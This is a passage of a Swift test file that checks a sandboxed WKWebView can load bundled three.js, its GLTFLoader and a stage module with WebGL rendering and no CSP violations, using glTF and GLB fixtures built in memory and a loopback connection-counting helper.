        renderView.elementPicker.enterPick()
        #expect(renderView.elementPicker.isPicking)
        renderView.elementPicker.exitPick()
        #expect(!renderView.elementPicker.isPicking)
    }

    @Test("bundled three.js r187, OrbitControls, GLTFLoader, and oppi/stage load via import map with WebGL and zero CSP violations")
    func simulatorBundledThreeAndOppiStageRunWithoutCSPViolations() async throws {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let manifest = SandboxWebLibraryManifest.loadBundled(bundle: appBundle)
        let viewHost = SandboxWebHost.makeViewHost()

        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <meta name="viewport" content="width=device-width, initial-scale=1">
          <title>Three Bundle Probe</title>
        </head>
        <body>
          <div id="hud" style="height:24px">HUD</div>
          <script type="module">
            import * as THREE from "three";
            import { OrbitControls } from "three/addons/controls/OrbitControls.js";
            import { GLTFLoader } from "three/addons/loaders/GLTFLoader.js";
            import { stage } from "oppi/stage";

            const raf = () => new Promise((resolve) => requestAnimationFrame(resolve));

            try {
              const s = stage();
              const origRender = s.renderer.render.bind(s.renderer);
              let renderCalls = 0;
              s.renderer.render = (...args) => {
                renderCalls += 1;
                return origRender(...args);
              };

              const mesh = new THREE.Mesh(
                new THREE.TorusKnotGeometry(1, 0.3, 64, 16),
                new THREE.MeshStandardMaterial({ color: 0xe07020 })
              );
              s.scene.add(mesh);

              const origError = console.error;
              let caughtErrors = 0;
              console.error = () => {
                caughtErrors += 1;
              };

              let selfUnsubRan = 0;
              let afterSelfUnsubRan = 0;
              const stopSelf = s.onFrame(() => {
                selfUnsubRan += 1;
                stopSelf();
              });
              const stopAfterSelf = s.onFrame(() => {
                afterSelfUnsubRan += 1;
              });

              let throwCalls = 0;
              const stopThrow = s.onFrame(() => {
                throwCalls += 1;
                throw new Error("expected-frame-error");
              });

              let frames = 0;
              let minElapsed = Infinity;
              let lastElapsed = -1;
              let monotonicElapsed = true;
              const stop = s.onFrame((dt, elapsed) => {
                mesh.rotation.y += dt;
                frames += 1;
                if (elapsed < minElapsed) minElapsed = elapsed;
                if (elapsed < lastElapsed) monotonicElapsed = false;
                lastElapsed = elapsed;
              });

              await raf();
              await raf();
              await raf();
              stopAfterSelf();
              stopThrow();
              stop();
              console.error = origError;

              s.controls.enabled = false;
              const framesAtStop = frames;
              // Drain any rAF already queued before stop(), then verify two rAF ticks render nothing.
              await raf();
              const rendersBeforeIdle = renderCalls;
              await raf();
              await raf();
              const framesAfterStop = frames - framesAtStop;
              const rendersDuringIdle = renderCalls - rendersBeforeIdle;

              // s.render() while idle must render exactly once.
              const rendersBeforeManual = renderCalls;
              s.render();
              await raf();
              await raf();
              await raf();
              const manualRenders = renderCalls - rendersBeforeManual;

              const gl = s.renderer.getContext();
              const glError = gl ? gl.getError() : -1;
              const glNoError = gl ? gl.NO_ERROR : 0;
              const canvasWidth = s.renderer.domElement.width;
              const canvasHeight = s.renderer.domElement.height;
              const canvasClientHeight = s.renderer.domElement.clientHeight;

              s.dispose();
              const canvasCountAfterDispose = document.querySelectorAll("canvas").length;
              const rendersBeforePostDispose = renderCalls;
              s.render();
              await raf();
              await raf();
              const rendersAfterDispose = renderCalls - rendersBeforePostDispose;

              window.__threeProbeResult = {
                revision: String(THREE.REVISION),
                hasOrbitControls: s.controls instanceof OrbitControls,
                controlsDisabled: s.controls.enabled === false,
                hasGLTFLoader: typeof GLTFLoader === "function",
                hasWebGLRenderer: s.renderer instanceof THREE.WebGLRenderer,
                hasWebGLContext: gl !== null,
                glError,
                glNoError,
                canvasWidth,
                canvasHeight,
                canvasClientHeight,
                frames,
                minElapsed,
                monotonicElapsed,
                selfUnsubRan,
                afterSelfUnsubRan,
                throwCalls,
                caughtErrors,
                framesAfterStop,
                rendersDuringIdle,
                manualRenders,
                canvasCountAfterDispose,
                rendersAfterDispose,
                violations: window.__violations || [],
                error: null
              };
            } catch (err) {
              window.__threeProbeResult = {
                error: String(err),
                violations: window.__violations || []
              };
            }
            window.__threeProbeDone = true;
          </script>
        </body>
        </html>
        """

        let pageSource = MemoryPageSource(files: [
            "index.html": (Data(html.utf8), "text/html"),
        ])
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: pageSource,
            manifest: manifest,
            libraryResourceRootURL: appBundle.resourceURL
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        config.userContentController.addUserScript(WKUserScript(
            source: """
            window.__violations = [];
            document.addEventListener("securitypolicyviolation", e => {
              window.__violations.push(`${e.effectiveDirective}:${e.blockedURI}`);
            });
            """,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: true
        ))

        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        let entryURL = try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))
        webView.load(URLRequest(url: entryURL))
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { delegate.didFinish })

        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline {
            if let done = try? await webView.evaluateJavaScript("Boolean(window.__threeProbeDone)") as? Bool, done {
                break
            }
            try? await Task.sleep(for: .milliseconds(50))
        }

        let result = try #require(try await webView.evaluateJavaScript("window.__threeProbeResult") as? [String: Any])
        #expect(result["error"] is NSNull || result["error"] == nil, "Probe error: \(String(describing: result["error"]))")
        #expect(result["revision"] as? String == "187")
        #expect(result["hasOrbitControls"] as? Bool == true)
        #expect(result["controlsDisabled"] as? Bool == true)
        #expect(result["hasGLTFLoader"] as? Bool == true)
        #expect(result["hasWebGLRenderer"] as? Bool == true)
        #expect(result["hasWebGLContext"] as? Bool == true)
        #expect((result["glError"] as? Int) == (result["glNoError"] as? Int))
        #expect((result["canvasWidth"] as? Int ?? 0) > 0)
        #expect((result["canvasHeight"] as? Int ?? 0) > 0)
        #expect((result["canvasClientHeight"] as? Int ?? 0) > 300)
        #expect((result["frames"] as? Int ?? 0) >= 2)
        #expect((result["minElapsed"] as? Double ?? -1) >= 0)
        #expect(result["monotonicElapsed"] as? Bool == true)
        #expect((result["selfUnsubRan"] as? Int ?? 0) == 1)
        #expect((result["afterSelfUnsubRan"] as? Int ?? 0) >= 2)
        #expect((result["throwCalls"] as? Int ?? 0) >= 2)
        #expect((result["caughtErrors"] as? Int ?? 0) >= 2)
        #expect((result["framesAfterStop"] as? Int ?? -1) == 0)
        #expect((result["rendersDuringIdle"] as? Int ?? -1) == 0)
        #expect((result["manualRenders"] as? Int ?? -1) == 1)
        #expect((result["canvasCountAfterDispose"] as? Int ?? -1) == 0)
        #expect((result["rendersAfterDispose"] as? Int ?? -1) == 0)
        let violations = (result["violations"] as? [String]) ?? []
        #expect(violations.isEmpty, "Unexpected CSP violations: \(violations)")
    }

    @Test("GLTFLoader parses a self-contained .gltf (data: buffer) and loads a .glb with embedded 1x1 PNG texture")
    func simulatorGLTFLoaderLoadsDataURIAndEmbeddedTextureGLB() async throws {
        let appBundle = Bundle(for: HTMLRenderView.self)
        let manifest = SandboxWebLibraryManifest.loadBundled(bundle: appBundle)
        let viewHost = SandboxWebHost.makeViewHost()

        let gltfJSON = Self.makeMinimalDataURIGLTF()
        let glbData = try Self.makeTexturedTriangleGLB()

        let html = """
        <!doctype html>
        <html>
        <head>
          <meta charset="utf-8">
          <title>GLTFLoader Probe</title>
        </head>
        <body>
          <script type="module">
            import { GLTFLoader } from "three/addons/loaders/GLTFLoader.js";

            const loader = new GLTFLoader();
            const out = {
              gltfVertexCount: 0,
              gltfError: null,
              glbVertexCount: 0,
              glbHasTexture: false,
              glbTextureWidth: 0,
              glbTextureHeight: 0,
              glbError: null,
              violations: []
            };

            function firstMesh(root) {
              let found = null;
              root.traverse((obj) => {
                if (!found && obj.isMesh) found = obj;
              });
              return found;
            }

            try {
              const gltfText = await (await fetch("./triangle.gltf")).text();
              const gltf = await loader.parseAsync(gltfText, "./");
              const mesh = firstMesh(gltf.scene);
              out.gltfVertexCount = mesh?.geometry?.attributes?.position?.count ?? 0;
            } catch (err) {
              out.gltfError = String(err);
            }

            try {
              const glb = await loader.loadAsync("./textured.glb");
              const mesh = firstMesh(glb.scene);
              out.glbVertexCount = mesh?.geometry?.attributes?.position?.count ?? 0;
              const tex = mesh?.material?.map;
              if (tex && tex.isTexture && tex.image) {
                out.glbHasTexture = true;
                out.glbTextureWidth = tex.image.width || 0;
                out.glbTextureHeight = tex.image.height || 0;
              }
            } catch (err) {
              out.glbError = String(err);
            }

            await new Promise((resolve) => setTimeout(resolve, 100));
            out.violations = window.__violations || [];
            window.__gltfProbeResult = out;
            window.__gltfProbeDone = true;
          </script>
        </body>
        </html>
        """

        let pageSource = MemoryPageSource(files: [
            "index.html": (Data(html.utf8), "text/html"),
            "triangle.gltf": (Data(gltfJSON.utf8), "model/gltf+json"),
            "textured.glb": (glbData, "model/gltf-binary"),
        ])
        let handler = SandboxWebSchemeHandler(
            viewHost: viewHost,
            pageSource: pageSource,
            manifest: manifest,
            libraryResourceRootURL: appBundle.resourceURL
        )
        let delegate = ProbeDelegate(allowedHost: viewHost)
        let config = SandboxWebHost.makeHostedDocumentConfiguration(schemeHandler: handler)
        #expect(await SandboxWebHost.installNetworkBlocker(in: config.userContentController))
        config.userContentController.addUserScript(WKUserScript(
            source: """
            window.__violations = [];
            document.addEventListener("securitypolicyviolation", e => {
              window.__violations.push(`${e.effectiveDirective}:${e.blockedURI}`);
            });
            """,
            injectionTime: .atDocumentStart,
            forMainFrameOnly: true
        ))

        let window = makeTestWindow(frame: CGRect(x: 0, y: 0, width: 320, height: 480))
        let webView = WKWebView(frame: window.bounds, configuration: config)
        webView.navigationDelegate = delegate
        webView.uiDelegate = delegate
        window.addSubview(webView)
        window.isHidden = false
        defer { window.isHidden = true }

        let entryURL = try #require(SandboxWebHost.pageURL(viewHost: viewHost, relativePath: "index.html"))
        webView.load(URLRequest(url: entryURL))
        #expect(await waitForMainActorCondition(timeout: .seconds(10)) { delegate.didFinish })

        let deadline = ContinuousClock.now + .seconds(10)
        while ContinuousClock.now < deadline {
            if let done = try? await webView.evaluateJavaScript("Boolean(window.__gltfProbeDone)") as? Bool, done {
                break
            }
            try? await Task.sleep(for: .milliseconds(50))
        }

        let result = try #require(try await webView.evaluateJavaScript("window.__gltfProbeResult") as? [String: Any])
        let violations = (result["violations"] as? [String]) ?? []
        #expect(
            result["glbError"] is NSNull || result["glbError"] == nil,
            "glbError=\(String(describing: result["glbError"])) violations=\(violations)"
        )
        #expect(result["glbVertexCount"] as? Int == 3, "violations=\(violations)")

        #expect(
            result["gltfError"] is NSNull || result["gltfError"] == nil,
            "gltfError=\(String(describing: result["gltfError"])) violations=\(violations)"
        )
        #expect(result["gltfVertexCount"] as? Int == 3, "violations=\(violations)")
        #expect(result["glbHasTexture"] as? Bool == true, "violations=\(violations)")
        #expect(result["glbTextureWidth"] as? Int == 1)
        #expect(result["glbTextureHeight"] as? Int == 1)
        #expect(violations.isEmpty, "Unexpected CSP violations: \(violations)")
    }

    private static func makeMinimalDataURIGLTF() -> String {
        let positions: [Float] = [0, 0, 0, 1, 0, 0, 0, 1, 0]
        var bin = Data(capacity: 36)
        for value in positions {
            var bits = value.bitPattern.littleEndian
            withUnsafeBytes(of: &bits) { bin.append(contentsOf: $0) }
        }
        let dataURI = "data:application/octet-stream;base64,\(bin.base64EncodedString())"
        return """
        {
          "asset": { "version": "2.0" },
          "scene": 0,
          "scenes": [{ "nodes": [0] }],
          "nodes": [{ "mesh": 0 }],
          "meshes": [{ "primitives": [{ "attributes": { "POSITION": 0 } }] }],
          "accessors": [{
            "bufferView": 0,
            "componentType": 5126,
            "count": 3,
            "type": "VEC3",
            "min": [0, 0, 0],
            "max": [1, 1, 0]
          }],
          "bufferViews": [{ "buffer": 0, "byteOffset": 0, "byteLength": 36 }],
          "buffers": [{ "uri": "\(dataURI)", "byteLength": 36 }]
        }
        """
    }

    private static func makeTexturedTriangleGLB() throws -> Data {
        let pngBase64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADElEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC"
        let pngData = try #require(Data(base64Encoded: pngBase64))

        let positions: [Float] = [0, 0, 0, 1, 0, 0, 0, 1, 0]
        let uvs: [Float] = [0, 0, 1, 0, 0, 1]
        var binChunk = Data()
        for value in positions + uvs {
            var bits = value.bitPattern.littleEndian
            withUnsafeBytes(of: &bits) { binChunk.append(contentsOf: $0) }
        }
        let pngOffset = binChunk.count
        binChunk.append(pngData)
        while binChunk.count % 4 != 0 {
            binChunk.append(0x00)
        }

        let gltfJSON = """
        {
          "asset": { "version": "2.0" },
          "scene": 0,
          "scenes": [{ "nodes": [0] }],
          "nodes": [{ "mesh": 0 }],
          "meshes": [{ "primitives": [{ "attributes": { "POSITION": 0, "TEXCOORD_0": 1 }, "material": 0 }] }],
          "materials": [{ "pbrMetallicRoughness": { "baseColorTexture": { "index": 0 } } }],
          "textures": [{ "source": 0 }],
          "images": [{ "bufferView": 2, "mimeType": "image/png" }],
          "accessors": [
            { "bufferView": 0, "componentType": 5126, "count": 3, "type": "VEC3", "min": [0, 0, 0], "max": [1, 1, 0] },
            { "bufferView": 1, "componentType": 5126, "count": 3, "type": "VEC2" }
          ],
          "bufferViews": [
            { "buffer": 0, "byteOffset": 0, "byteLength": 36 },
            { "buffer": 0, "byteOffset": 36, "byteLength": 24 },
            { "buffer": 0, "byteOffset": \(pngOffset), "byteLength": \(pngData.count) }
          ],
          "buffers": [{ "byteLength": \(binChunk.count) }]
        }
        """
        var jsonChunk = Data(gltfJSON.utf8)
        while jsonChunk.count % 4 != 0 {
            jsonChunk.append(0x20)
        }

        let totalLength = UInt32(12 + 8 + jsonChunk.count + 8 + binChunk.count)
        var glb = Data(capacity: Int(totalLength))
        func appendUInt32(_ value: UInt32) {
            var le = value.littleEndian
            withUnsafeBytes(of: &le) { glb.append(contentsOf: $0) }
        }
        appendUInt32(0x4654_6C67)
        appendUInt32(2)
        appendUInt32(totalLength)
        appendUInt32(UInt32(jsonChunk.count))
        appendUInt32(0x4E4F_534A)
        glb.append(jsonChunk)
        appendUInt32(UInt32(binChunk.count))
        appendUInt32(0x004E_4942)
        glb.append(binChunk)
        return glb
    }
}

/// A listener on a local address (127.0.0.1 unless given) that counts the connections (TCP) or flows (UDP) a page opens to it.
private final class LoopbackListener: @unchecked Sendable {
    private let listener: NWListener
    private let lock = NSLock()
    private var connections = 0

    var connectionCount: Int { lock.withLock { connections } }

    init(parameters: NWParameters, host: NWEndpoint.Host = "127.0.0.1") throws {
        parameters.requiredLocalEndpoint = .hostPort(host: host, port: .any)
        listener = try NWListener(using: parameters)
        listener.newConnectionHandler = { [weak self] connection in
            self?.lock.withLock { self?.connections += 1 }
            connection.start(queue: .global())
        }
    }

    /// The bound port once listening, or nil if it never got there.
    func ready() async -> UInt16? {
        await withCheckedContinuation { continuation in
            let once = LockedArray<Bool>()
            listener.stateUpdateHandler = { [listener] state in
                switch state {
                case .ready, .failed, .cancelled:
                    guard once.snapshot.isEmpty else { return }
                    once.append(true)
                    continuation.resume(returning: state == .ready ? listener.port?.rawValue : nil)
                default:
                    break
                }
            }
            listener.start(queue: .global())
        }
    }

    func cancel() {
        listener.cancel()
    }
}

private final class LockedArray<Element: Sendable>: @unchecked Sendable {
    private let lock = NSLock()
    private var storage: [Element] = []

    func append(_ value: Element) {
        lock.withLock { storage.append(value) }
    }

    var snapshot: [Element] {
        lock.withLock { storage }
    }
}
